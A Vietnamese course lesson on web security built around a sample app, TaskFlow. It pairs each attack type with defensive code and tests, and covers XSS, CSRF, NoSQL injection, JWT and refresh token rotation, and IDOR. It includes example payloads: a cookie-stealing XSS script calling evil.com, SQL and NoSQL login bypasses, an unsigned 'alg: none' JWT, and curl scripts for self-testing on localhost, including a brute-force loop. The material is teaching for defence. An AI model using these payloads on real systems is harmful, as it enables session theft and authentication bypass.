# Bài 9: Bảo mật Web

> Tương ứng **Lec 9 – Web Security**. Đây là phần TaskFlow đầu tư nhiều nhất. Mỗi lỗ hổng trong bài đều có **code phòng thủ** và **test tự động** chứng minh nó bị chặn.

## Bảng tổng hợp

| Tấn công | Phòng thủ trong TaskFlow | File | Test |
|---|---|---|---|
| XSS | React tự escape + CSP + refresh token trong cookie HttpOnly | `TaskCard.jsx`, `nginx/security-headers.conf` | thử bằng UI (bên dưới) |
| CSRF | SameSite=Strict + kiểm tra Origin + access token gửi qua header | `auth.controller.js`, `middlewares/security.js` | `refresh từ origin lạ bị chặn` |
| NoSQL Injection | Zod ép kiểu + xoá key `$` + `sanitizeFilter` + escape regex | `validate.js`, `sanitize.js`, `config/db.js` | `NoSQL injection {"$ne": null} bị chặn` |
| Lộ mật khẩu | bcrypt (cost 10) + `select: false` | `auth.service.js`, `models/User.js` | `không được lộ hash mật khẩu` |
| Dò tài khoản (user enumeration) | thông báo lỗi chung + so sánh với hash giả | `auth.service.js` | |
| Brute-force | rate limit 20 lần / 15 phút | `middlewares/security.js` | |
| Giả mạo JWT | ký HS256, chỉ chấp nhận đúng thuật toán, access token sống 15 phút | `utils/tokens.js` | `/me cần token` |
| Đánh cắp refresh token | rotation + phát hiện dùng lại + lưu hash | `auth.service.js`, `models/RefreshToken.js` | 2 test rotation |
| IDOR | mọi truy vấn có `owner` + trả 404 | `task.service.js` | `IDOR: Bob không xem/sửa/xoá...` |
| Mass assignment | Zod loại bỏ field lạ (`role`, `owner`) | `validations/*.js` | `client không tự gán được role admin` |
| Nghe lén mạng | HTTPS/TLS + cookie `Secure` | bài 10 | |
| Clickjacking, MIME sniffing | `X-Frame-Options`, `X-Content-Type-Options` (helmet + nginx) | `app.js`, `security-headers.conf` | |

---

## 1. XSS (Cross-Site Scripting)

Kẻ tấn công **chèn JavaScript** vào trang và mã đó chạy trong trình duyệt của nạn nhân, từ đó đánh cắp token, thao tác thay người dùng...

| Loại | Payload nằm ở đâu | Ví dụ |
|---|---|---|
| **Stored** | lưu trong DB (bình luận, tên...) | `<script>fetch('//evil.com?c='+document.cookie)</script>` |
| **Reflected** | trên URL, server "phản chiếu" lại vào trang | `/search?q=<script>...</script>` |
| **DOM-based** | JS phía client tự ghi dữ liệu lấy từ URL vào DOM | `el.innerHTML = location.hash.slice(1)` |

**Phòng thủ:**
1. **Escape khi hiển thị**: đổi `<` thành `&lt;`. **React làm việc này mặc định** với mọi giá trị trong `{...}`. Chỉ `dangerouslySetInnerHTML` là bỏ qua bước này (TaskFlow không dùng). Nếu buộc phải hiển thị HTML do người dùng nhập, hãy làm sạch bằng `DOMPurify.sanitize()`.
2. **Content Security Policy**: header `script-src 'self'` khiến trình duyệt **không chạy** script inline hay script từ domain lạ, dù có bị chèn được. Xem [nginx/security-headers.conf](../frontend/nginx/security-headers.conf).
3. **Giảm thiệt hại**: refresh token để trong cookie **HttpOnly** (JS không đọc được); access token chỉ để trong bộ nhớ.

**Thử ngay:** tạo task có tiêu đề `<img src=x onerror="alert('XSS')">`. Nó chỉ hiện ra dạng chữ, không có hộp thoại alert nào bật lên.

## 2. CSRF (Cross-Site Request Forgery)

Bạn đang đăng nhập `bank.com`, rồi mở `evil.com`. Trang này có một form ẩn tự submit tới `bank.com/transfer`. **Trình duyệt tự gửi kèm cookie** của bank.com nên ngân hàng tưởng đó là bạn.

**Phòng thủ:**

| Kỹ thuật | Cách hoạt động |
|---|---|
| **SameSite cookie** | `Strict`: không bao giờ gửi cookie trong request từ site khác. `Lax` (mặc định): chỉ gửi khi điều hướng GET cấp cao nhất. `None; Secure`: luôn gửi, cần cho OAuth/iframe. |
| **Kiểm tra Origin/Referer** | server từ chối request có header `Origin` lạ |
| **CSRF token** | server sinh token bí mật, form phải gửi kèm; site lạ không đọc được token này |
| **Double-submit cookie** | token nằm cả trong cookie lẫn header; server so sánh hai giá trị |

**TaskFlow:**
- API dữ liệu (`/api/tasks`) xác thực bằng header `Authorization: Bearer`. Trình duyệt **không tự gửi** header này, nên **miễn nhiễm CSRF** ngay từ thiết kế.
- Chỉ có `/api/auth/refresh` và `/logout` dùng cookie. Hai endpoint này được bảo vệ bằng `SameSite=Strict` + `path=/api/auth` + `checkOrigin` ([security.js](../backend/src/middlewares/security.js)).

## 3. SQL Injection và NoSQL Injection

**SQL injection** xảy ra khi dữ liệu người dùng bị nối thẳng vào câu SQL:

```js
const q = "SELECT * FROM users WHERE username = '" + user + "'";
// user = ' OR '1'='1   =>  WHERE username = '' OR '1'='1'   => luôn đúng => đăng nhập không cần mật khẩu
```

Các biến thể: UNION-based (lấy dữ liệu bảng khác), Blind boolean-based (đoán từng ký tự qua đúng/sai), Blind time-based (`SLEEP(5)`).

Phòng thủ: **parameterized query** `db.execute("... WHERE id = ?", [id])`, dùng ORM, validate theo danh sách cho phép (allowlist).

**NoSQL injection** (MongoDB): kẻ tấn công gửi **object toán tử** thay vì chuỗi:

```json
POST /api/auth/login
{ "email": "victim@x.com", "password": { "$ne": null } }
```

Nếu server viết `User.findOne({ email, password: req.body.password })` thì điều kiện mật khẩu thành "khác null", luôn đúng.

**TaskFlow có 4 lớp phòng thủ:**
1. **Zod** bắt `password` phải là **chuỗi**, nên object bị từ chối ngay với lỗi 400 ([validations/](../backend/src/validations/)).
2. **sanitizeBody** xoá mọi key bắt đầu bằng `$` ([sanitize.js](../backend/src/middlewares/sanitize.js)).
3. **`mongoose.set('sanitizeFilter', true)`**: Mongoose tự vô hiệu hoá toán tử trong filter; khi server *thật sự* cần toán tử thì phải đánh dấu `mongoose.trusted(...)` ([config/db.js](../backend/src/config/db.js)).
4. **Escape regex** trước khi tìm kiếm, tránh người dùng gửi pattern gây treo server (ReDoS) ([utils/regex.js](../backend/src/utils/regex.js)).

Ngoài ra, **mật khẩu không bao giờ được so sánh trong câu query**: server lấy hash ra rồi so bằng `bcrypt.compare`.

## 4. Xác thực (Authentication)

### Session-based và token-based

| | Session (cookie + sessionID) | Token (JWT) |
|---|---|---|
| Trạng thái | stateful: server lưu session | stateless: server không lưu gì |
| Mở rộng (scale) | cần kho session dùng chung (Redis) | dễ: server nào cũng tự kiểm tra được chữ ký |
| Thu hồi | dễ (xoá session) | khó (token còn hạn thì còn dùng được) |
| Hợp với | web render phía server | SPA, mobile, microservices |

**TaskFlow kết hợp cả hai**: access token JWT ngắn hạn (stateless) và refresh token **lưu trong DB** (thu hồi được). Đây là mô hình phổ biến trong thực tế.

### Lưu mật khẩu: bcrypt

```js
const hash = await bcrypt.hash('matkhau123', 10);
// $2b$10$E9qe3VdSahz6Lfl4ovRpBOsR0xg2DzPq4g95EZqXbkcNoFg0t4leW
//  │   │  └─ 22 ký tự salt ngẫu nhiên ─┘└── hash ──...
//  │   └─ cost factor: 2^10 vòng lặp (càng cao càng chậm => càng khó brute-force)
//  └─ phiên bản thuật toán
await bcrypt.compare('matkhau123', hash); // true
```

- **Không bao giờ** lưu mật khẩu dạng plaintext, và **không dùng MD5/SHA** cho mật khẩu (quá nhanh nên dễ bị brute-force).
- Salt ngẫu nhiên khiến hai người dùng chung một mật khẩu vẫn có hash khác nhau.
- bcrypt chỉ dùng 72 byte đầu tiên của mật khẩu, vì vậy schema giới hạn `max(72)`.

### Chống dò tài khoản (timing attack)

Nếu email không tồn tại mà server trả lỗi **ngay**, còn email tồn tại thì phải chạy bcrypt (khoảng 70ms), kẻ tấn công đo thời gian phản hồi là biết email nào đã đăng ký. TaskFlow luôn chạy `bcrypt.compare` (với một hash giả `DUMMY_HASH` nếu không có user) và trả **cùng một thông báo** "Email hoặc mật khẩu không đúng".

### Bảo mật session và cookie

| Cờ cookie | Tác dụng |
|---|---|
| `HttpOnly` | JS không đọc được (`document.cookie`), nên chống bị lấy cắp qua XSS |
| `Secure` | chỉ gửi qua HTTPS, chống nghe lén |
| `SameSite` | chống CSRF |
| `Path` | giới hạn đường dẫn nhận cookie |
| `Max-Age` | thời hạn |

Các tấn công khác: **session fixation** (ép nạn nhân dùng session ID do kẻ tấn công chọn; phòng bằng cách cấp ID mới sau khi đăng nhập) và **session hijacking** (đánh cắp session ID; phòng bằng HTTPS, HttpOnly, Secure, SameSite). Nên có thêm: **timeout** phiên, **xác thực lại** trước thao tác nhạy cảm, và **MFA**.

## 5. JWT

JWT có dạng `header.payload.signature`, mỗi phần mã hoá Base64URL:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 . eyJzdWIiOiI2YjI4Li4uIiwicm9sZSI6InVzZXIiLCJleHAiOjE3...} . KMUFsIDTnFmyG3nMiGM6H9F...
{"alg":"HS256","typ":"JWT"}            {"sub":"6b28...","role":"user","iat":...,"exp":...}       HMAC-SHA256(header.payload, secret)
```

- JWT **được ký, không được mã hoá**: ai có token cũng decode được payload (thử dán vào jwt.io). Vì vậy **không bao giờ** đặt thông tin nhạy cảm vào payload.
- Chữ ký đảm bảo **không ai sửa được** payload (ví dụ đổi `role` thành `admin`) nếu không có secret.
- Khi verify, **chỉ định rõ thuật toán** `{ algorithms: ['HS256'] }` để chặn tấn công `alg: none` ([utils/tokens.js](../backend/src/utils/tokens.js)).

### Access token và refresh token

| | Access token | Refresh token |
|---|---|---|
| Thời hạn | ngắn (15 phút) | dài (7 ngày) |
| Gửi kèm | mọi request API (header `Authorization`) | chỉ khi gọi `/api/auth/refresh` (cookie) |
| Lưu ở đâu (TaskFlow) | **bộ nhớ JS** (biến trong `client.js`) | **cookie HttpOnly, Secure, SameSite=Strict** |
| Nếu bị lộ | rủi ro trung bình (sớm hết hạn) | rủi ro cao, nên phải có rotation |

**Luồng hoạt động của TaskFlow:**

```
Đăng nhập ──► server trả accessToken (JSON) + Set-Cookie: refreshToken (HttpOnly)
Gọi API   ──► Authorization: Bearer <accessToken>
15 phút sau: 401 TOKEN_EXPIRED ──► interceptor tự gọi POST /auth/refresh (trình duyệt tự gửi cookie)
           ──► server: thu hồi refresh token cũ, cấp cặp mới ──► interceptor gửi lại request ban đầu
F5 trang  ──► access token trong bộ nhớ mất ──► AuthContext gọi /auth/refresh để khôi phục phiên
```

### Refresh token rotation

Mỗi refresh token chỉ dùng được **một lần**. Nếu một token **đã dùng rồi** lại được gửi lên, nghĩa là có hai bên đang giữ nó (người dùng thật và kẻ trộm). Server khi đó **thu hồi toàn bộ** phiên của user ([auth.service.js](../backend/src/services/auth.service.js), hàm `refresh`).

> **Bài học thực tế từ chính project này:** khi chạy test giao diện, người dùng bấm F5 hai lần thật nhanh. Request refresh đầu tiên bị trình duyệt huỷ *sau khi* server đã rotate nhưng *trước khi* kịp lưu cookie mới, nên lần sau trình duyệt gửi lại token cũ. Server tưởng là trộm và đăng xuất người dùng. Cách sửa: **thời gian ân hạn** 10 giây cho token vừa rotate (`REFRESH_REUSE_GRACE_SECONDS`). Tương tự, phía client có cơ chế *single flight* để nhiều request hết hạn cùng lúc chỉ gọi refresh **một lần**.

Thêm nữa: DB chỉ lưu **SHA-256 của refresh token**, không lưu token gốc (giống cách lưu mật khẩu), và có TTL index để MongoDB tự xoá token hết hạn.

### localStorage hay cookie HttpOnly?

| | localStorage | Cookie HttpOnly |
|---|---|---|
| XSS đọc được? | **có** | không |
| Tự gửi kèm request (nguy cơ CSRF)? | không | có, nên cần SameSite |
| Hợp với | (không khuyến khích lưu token) | refresh token |

## 6. Phân quyền (Authorization)

- **RBAC** (Role-Based Access Control): quyền gắn theo vai trò (user, editor, admin). Xem `requireRole('admin')` trong [middlewares/auth.js](../backend/src/middlewares/auth.js). **Luôn kiểm tra ở server.**
- **IDOR** (Insecure Direct Object Reference): đổi `GET /api/tasks/123` thành `/api/tasks/124` là xem được task của người khác.
  - Code lỗi: `Task.findById(req.params.id)`
  - Code an toàn: `Task.findOne({ _id: req.params.id, owner: req.user.id })` ([task.service.js](../backend/src/services/task.service.js))
  - Trả **404** thay vì 403 để không tiết lộ là tài nguyên có tồn tại.
- **Mass assignment**: client gửi thêm `"role": "admin"` hoặc `"owner": "<id người khác>"`. Zod chỉ giữ lại các field đã khai báo; `owner` luôn lấy từ `req.user.id`.

## 7. Bảo mật tầng giao thức

### HTTPS / TLS

TLS cung cấp 3 thứ: **mã hoá** (không ai đọc trộm được), **toàn vẹn** (không ai sửa được dữ liệu trên đường truyền), và **xác thực server** (đúng là `example.com` thật, nhờ **chứng chỉ** do CA ký theo chuỗi Root CA → Intermediate CA → chứng chỉ server).

HTTPS = HTTP + TLS. Khi deploy thật (bài 10) bắt buộc dùng HTTPS: PaaS cấp sẵn, còn VPS thì dùng Let's Encrypt (miễn phí) và đặt `COOKIE_SECURE=true`.

### SOP và CORS

- **Same-Origin Policy**: *nhúng* tài nguyên khác origin thì được (`<img>`, `<script src>`, submit form), nhưng *đọc* response khác origin bằng JS thì bị chặn.
- **CORS** nới lỏng SOP một cách có kiểm soát (xem bài 7). TaskFlow chỉ cho phép các origin trong `CLIENT_ORIGINS`, **không** dùng `*` khi có credentials.

### Rate limiting

- **Fixed window**: đếm số request trong mỗi khung thời gian cố định (TaskFlow: 20 lần đăng nhập/đăng ký mỗi 15 phút cho mỗi IP, dùng `express-rate-limit`).
- **Token bucket**: mỗi client có một "xô" N token, token được nạp lại đều đặn, mỗi request tiêu một token. Cách này mượt hơn fixed window.

### OAuth2 (đăng nhập bằng Google...)

Người dùng đăng nhập ở Google → Google redirect về app kèm `?code=...` → **server** của app đổi `code` (cùng `client_secret`) lấy access token → dùng token gọi API của Google. App không bao giờ thấy mật khẩu Google của người dùng.

### Security headers (helmet + nginx)

`Content-Security-Policy`, `X-Frame-Options: DENY` (chống clickjacking), `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Strict-Transport-Security` (helmet tự thêm, bắt buộc dùng HTTPS).

## 8. Tự tấn công TaskFlow (chạy khi project đang bật)

```bash
B=http://localhost:8080
# 1. NoSQL injection => 400
curl -s -X POST $B/api/auth/login -H "Content-Type: application/json" \
  -d '{"email":"demo@taskflow.vn","password":{"$ne":null}}'

# 2. CSRF: gọi refresh từ origin lạ => 403
curl -s -X POST $B/api/auth/refresh -H "Origin: https://evil.com"

# 3. Mass assignment: tự phong admin => role vẫn là "user"
curl -s -X POST $B/api/auth/register -H "Content-Type: application/json" \
  -d '{"name":"Hacker","email":"h@x.com","password":"matkhau123","role":"admin"}'

# 4. JWT giả: sửa payload rồi gửi => 401
curl -s $B/api/auth/me -H "Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0."

# 5. Brute force: chạy 25 lần => các lần đầu 401, vượt 20 request/15 phút thì nhận 429
#    (bộ đếm tính cả đăng ký/đăng nhập trước đó của bạn; khởi động lại backend để reset)
for i in $(seq 25); do curl -s -o /dev/null -w "%{http_code} " -X POST $B/api/auth/login \
  -H "Content-Type: application/json" -d '{"email":"a@b.com","password":"sai-mat-khau"}'; done
```

IDOR: tạo 2 tài khoản, lấy `id` task của tài khoản A, rồi dùng token của B gọi `GET /api/tasks/<id>`. Kết quả là 404.

## 9. Tự kiểm tra

<details><summary>1. Ba loại XSS khác nhau ở điểm nào? React chống XSS thế nào, và khi nào React không chống được?</summary>

Stored: payload lưu trong DB. Reflected: payload nằm trên URL và được server phản chiếu lại. DOM-based: JS phía client tự ghi dữ liệu không tin cậy vào DOM, server không liên quan. React escape mọi giá trị trong `{}`. React không chống được khi dùng `dangerouslySetInnerHTML`, khi gán `href={userInput}` với giá trị `javascript:...`, hoặc khi thao tác DOM trực tiếp bằng `innerHTML`.
</details>

<details><summary>2. Vì sao API dùng header Authorization: Bearer "miễn nhiễm" CSRF?</summary>

CSRF dựa vào việc trình duyệt **tự động** gửi kèm cookie. Header Authorization phải do JS của chính trang thêm vào, mà trang của kẻ tấn công (khác origin) không đọc được token (do SOP) nên không thể giả mạo.
</details>

<details><summary>3. JWT có mã hoá payload không? Ai đó sửa "role":"user" thành "admin" thì sao?</summary>

Không, payload chỉ được mã hoá Base64URL nên ai cũng đọc được. Sửa payload thì chữ ký không còn khớp (vì không có secret để ký lại), server verify thất bại và trả 401.
</details>

<details><summary>4. Vì sao không lưu refresh token trong localStorage?</summary>

Mọi đoạn JS chạy trên trang (kể cả mã XSS) đều đọc được localStorage. Refresh token sống lâu, nếu bị lộ thì kẻ tấn công duy trì phiên rất lâu. Cookie HttpOnly thì JS không đọc được.
</details>

<details><summary>5. IDOR là gì? Vì sao TaskFlow trả 404 thay vì 403?</summary>

IDOR là truy cập tài nguyên của người khác bằng cách đổi ID trong request, do server không kiểm tra quyền sở hữu. Trả 404 để không tiết lộ thông tin rằng "ID này có tồn tại nhưng không phải của bạn".
</details>

<details><summary>6. Refresh token rotation phát hiện token bị đánh cắp như thế nào?</summary>

Mỗi token chỉ dùng một lần. Nếu kẻ trộm và người dùng thật cùng giữ một token, ai dùng sau sẽ gửi lên một token **đã bị thu hồi**. Server nhận ra việc dùng lại này và thu hồi toàn bộ phiên, buộc đăng nhập lại; kẻ trộm cũng mất quyền truy cập.
</details>

## 10. Bài tập

1. Làm các lab miễn phí tại **PortSwigger Web Security Academy** (link trong slide): bắt đầu với *SQL injection*, *XSS*, *CSRF*, *Access control (IDOR)*.
2. Thêm khoá tài khoản tạm thời: đăng nhập sai 5 lần liên tiếp thì khoá 15 phút. Lưu `failedLogins` và `lockedUntil` trong model User.
3. Thêm "Đăng xuất khỏi mọi thiết bị": endpoint thu hồi **mọi** refresh token của user.
4. Thử tắt `sanitizeFilter` và `sanitizeBody`, đồng thời sửa `loginSchema` cho `password: z.any()`. Chạy lại test NoSQL injection để xem nó có còn bị chặn không, giải thích vì sao, rồi **hoàn tác** các thay đổi.
